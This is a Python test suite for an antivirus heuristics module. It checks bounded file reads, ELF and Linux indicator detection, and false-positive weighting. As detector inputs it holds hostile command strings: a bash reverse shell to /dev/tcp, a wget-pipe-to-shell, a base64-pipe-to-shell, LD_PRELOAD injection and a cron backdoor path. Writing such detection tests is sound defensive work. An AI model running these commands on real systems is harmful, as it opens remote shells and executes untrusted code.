"""Regression + mutation tests for security/antivirus/heuristics.py (H252).

H252 covers three findings:

1. **Unbounded file read** — ``analyze`` did ``content = f.read()`` with no size
   cap, so a large/sparse file exhausted memory during a scan.
2. **Windows-centric coverage** — ``DANGEROUS_PATTERNS`` were PE/PowerShell
   oriented, giving poor Linux/ELF coverage on a Linux-based OS.
3. **False positives** — ``reverse_tcp <ip>`` (and other dual-use indicators)
   scored the same as high-confidence malware patterns, so a lone incidental
   match could push a file toward malicious.

These tests pin the fix:
* reads are bounded to ``max_scan_bytes`` (default 1 MiB), with a ``truncated``
  flag and no pattern match from beyond the cap;
* ELF magic and Linux indicators are recognised;
* dual-use patterns carry a lower weight and MALICIOUS requires corroboration
  (>= 2 independent signals).

Author:  Umer OS Project
License: GPL-3.0 (GNU General Public License v3)
"""

import os
import tempfile
import unittest

from security.antivirus.heuristics import (
    HeuristicAnalyzer,
    HeuristicVerdict,
)


def _write(tmp, name, data: bytes):
    path = os.path.join(tmp, name)
    with open(path, "wb") as f:
        f.write(data)
    return path


class BoundedRead(unittest.TestCase):
    """H252: analyze must not read the whole file into memory."""

    def test_default_cap_is_one_mib(self):
        self.assertEqual(HeuristicAnalyzer.MAX_SCAN_BYTES, 1024 * 1024)
        self.assertEqual(HeuristicAnalyzer().max_scan_bytes, 1024 * 1024)

    def test_read_bounded_never_exceeds_limit(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = _write(tmp, "big.bin", b"A" * 4096)
            a = HeuristicAnalyzer(max_scan_bytes=64)
            data, truncated = a._read_bounded(path)
            self.assertLessEqual(len(data), 64)
            self.assertTrue(truncated)

    def test_exact_limit_not_truncated(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = _write(tmp, "exact.bin", b"B" * 64)
            a = HeuristicAnalyzer(max_scan_bytes=64)
            data, truncated = a._read_bounded(path)
            self.assertEqual(len(data), 64)
            self.assertFalse(truncated)

    def test_pattern_beyond_cap_is_not_seen(self):
        with tempfile.TemporaryDirectory() as tmp:
            # "mimikatz" sits past the 64-byte cap.
            data = b"A" * 100 + b"mimikatz" + b"B" * 100
            path = _write(tmp, "late.bin", data)
            a = HeuristicAnalyzer(max_scan_bytes=64)
            res = a.analyze(path)
            self.assertTrue(res.truncated)
            self.assertFalse(any("Credential dumping" in r for r in res.reasons))

    def test_pattern_within_cap_is_seen(self):
        with tempfile.TemporaryDirectory() as tmp:
            data = b"mimikatz" + b"A" * 500
            path = _write(tmp, "early.bin", data)
            a = HeuristicAnalyzer(max_scan_bytes=64)
            res = a.analyze(path)
            self.assertTrue(res.truncated)
            self.assertTrue(any("Credential dumping" in r for r in res.reasons))

    def test_large_file_is_bounded(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = os.path.join(tmp, "large.bin")
            # 2 MiB of data; default analyzer reads at most 1 MiB.
            with open(path, "wb") as f:
                f.write(b"\x00" * (2 * 1024 * 1024))
            res = HeuristicAnalyzer().analyze(path)
            self.assertTrue(res.truncated)


class LinuxAndElfCoverage(unittest.TestCase):
    """H252: Linux/ELF coverage, not just Windows/PE."""

    def test_elf_magic_detected(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = _write(tmp, "prog", b"\x7fELF" + b"\x00" * 32)
            res = HeuristicAnalyzer().analyze(path)
            self.assertTrue(any("Linux executable (ELF)" in r for r in res.reasons))

    def test_linux_patterns_detected(self):
        cases = [
            ("LD_PRELOAD=/tmp/evil.so", "LD_PRELOAD"),
            ("/etc/cron.d/backdoor", "Persistence via cron"),
            ("chmod +s /tmp/x", "Setuid/setgid"),
            ("bash -i >& /dev/tcp/10.0.0.1/4444", "/dev/tcp"),
            ("base64 -d | sh", "base64 pipe"),
        ]
        a = HeuristicAnalyzer()
        for text, needle in cases:
            res = a.analyze_text(text)
            self.assertTrue(
                any(needle in r for r in res.reasons),
                f"{needle!r} not found in {res.reasons!r} for {text!r}",
            )


class FalsePositiveControl(unittest.TestCase):
    """H252: dual-use indicators are weighted lower and need corroboration."""

    def test_lone_reverse_tcp_is_clean(self):
        res = HeuristicAnalyzer().analyze_text("reverse_tcp 10.0.0.1")
        self.assertEqual(res.verdict, HeuristicVerdict.CLEAN)
        self.assertLess(res.score, 0.3)

    def test_lone_wget_pipe_sh_is_clean(self):
        res = HeuristicAnalyzer().analyze_text("wget http://x/script.sh | sh")
        self.assertEqual(res.verdict, HeuristicVerdict.CLEAN)

    def test_single_strong_pattern_is_suspicious_not_malicious(self):
        res = HeuristicAnalyzer().analyze_text("mimikatz")
        self.assertEqual(res.verdict, HeuristicVerdict.SUSPICIOUS)

    def test_two_strong_patterns_still_not_malicious(self):
        res = HeuristicAnalyzer().analyze_text("mimikatz CreateRemoteThread")
        self.assertEqual(res.verdict, HeuristicVerdict.SUSPICIOUS)

    def test_three_strong_patterns_are_malicious(self):
        res = HeuristicAnalyzer().analyze_text(
            "mimikatz CreateRemoteThread WriteProcessMemory"
        )
        self.assertEqual(res.verdict, HeuristicVerdict.MALICIOUS)

    def test_malicious_requires_corroboration_on_file(self):
        with tempfile.TemporaryDirectory() as tmp:
            # One pattern + high entropy + PE + script ext = many signals.
            path = _write(tmp, "x.ps1", b"MZ" + b"mimikatz" + bytes(range(256)) * 8)
            res = HeuristicAnalyzer().analyze(path)
            self.assertEqual(res.verdict, HeuristicVerdict.MALICIOUS)


class ExistingBehaviourPreserved(unittest.TestCase):
    def test_unreadable_file_is_suspicious(self):
        with tempfile.TemporaryDirectory() as tmp:
            missing = os.path.join(tmp, "nope.bin")
            res = HeuristicAnalyzer().analyze(missing)
            self.assertEqual(res.verdict, HeuristicVerdict.SUSPICIOUS)
            self.assertTrue(any("Cannot read file" in r for r in res.reasons))

    def test_clean_text(self):
        res = HeuristicAnalyzer().analyze_text("hello world, nothing to see")
        self.assertEqual(res.verdict, HeuristicVerdict.CLEAN)


if __name__ == "__main__":
    unittest.main()
